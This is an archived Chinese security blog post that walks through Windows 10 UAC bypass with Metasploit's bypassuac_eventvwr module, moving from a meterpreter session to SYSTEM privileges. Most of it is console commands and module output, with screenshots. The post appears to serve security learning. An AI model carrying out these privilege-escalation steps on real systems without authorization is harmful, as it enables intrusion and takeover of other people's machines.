---
title: metaspolit_bypassuac_win10
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/bypassuac-win10.html
published_at: '2017-02-26'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- windows
- ATT&CK
- Metasploit
summary: '视频 当你得一个meterpreter会话，却提不了权怎么办？？Demon：嘚吧嘚————此方法只能绕过本机防护机制，但是绕不过360等。以及此模块需更新最新版即可 第一步：搜索 bypassuac msf exploit(web_delivery)
  > search bypassuac 第二步: 使用提权模块，进行对...'
license: 版权归原作者所有
content_hash: sha256:57659952264df58315fb28fce95ddaa534abcbfd75739cc32c60ca064e3370ba
---

> **原文标题**：metaspolit_bypassuac_win10
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/bypassuac-win10.html>
> **发布日期**：2017-02-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 视频

当你得一个meterpreter会话，却提不了权怎么办？？
Demon：嘚吧嘚————**此方法只能绕过本机防护机制，但是绕不过360等。以及此模块需更新最新版即可**

## 第一步：搜索 bypassuac

```
msf exploit(web_delivery) > search bypassuac
```

## 第二步: 使用提权模块，进行对windows uac绕过。

```
msf  exploit(web_delivery) > use    exploit/windows/local/bypassuac_eventvwr
```

/// 查看模块选项 **msf exploit(bypassuac_eventvwr) >**  options

Module options (exploit/windows/local/bypassuac_eventvwr):

Name Current Setting Required Description

---

SESSION yes The session to run this module on.

Exploit target:

Id Name

---

0 Windows x86
/////////////

## 第三步： 设置回话 （比如说我这里的话说是1）那就设置1

```
msf exploit(bypassuac_eventvwr) > set SESSION 1   SESSION => 1
```

第四步： 执行exploit，执行提权。

```
msf exploit(bypassuac_eventvwr) > exploit
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/3347C261-C404-42C2-91DF-F0127E0EEBA2.png)

## 第五步 ：查看会话，在这里你可以发现有2个回话。

```
 msf exploit(bypassuac_eventvwr) > sessions
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/3B5F2DCE-F5FC-4BC0-90C7-C45341264BA1.png)

## 第六步：进入会话2。

进入meterpreter会话，进行进一步的提权操作.
以**及下面是提权前普通用户和 提权后system 最高权限对比！**

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/26313E4C-3102-491D-9AE9-966F3AF09478.png)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/465A28FB-C0F5-4D1B-A3B4-CF307434D661.png)

---
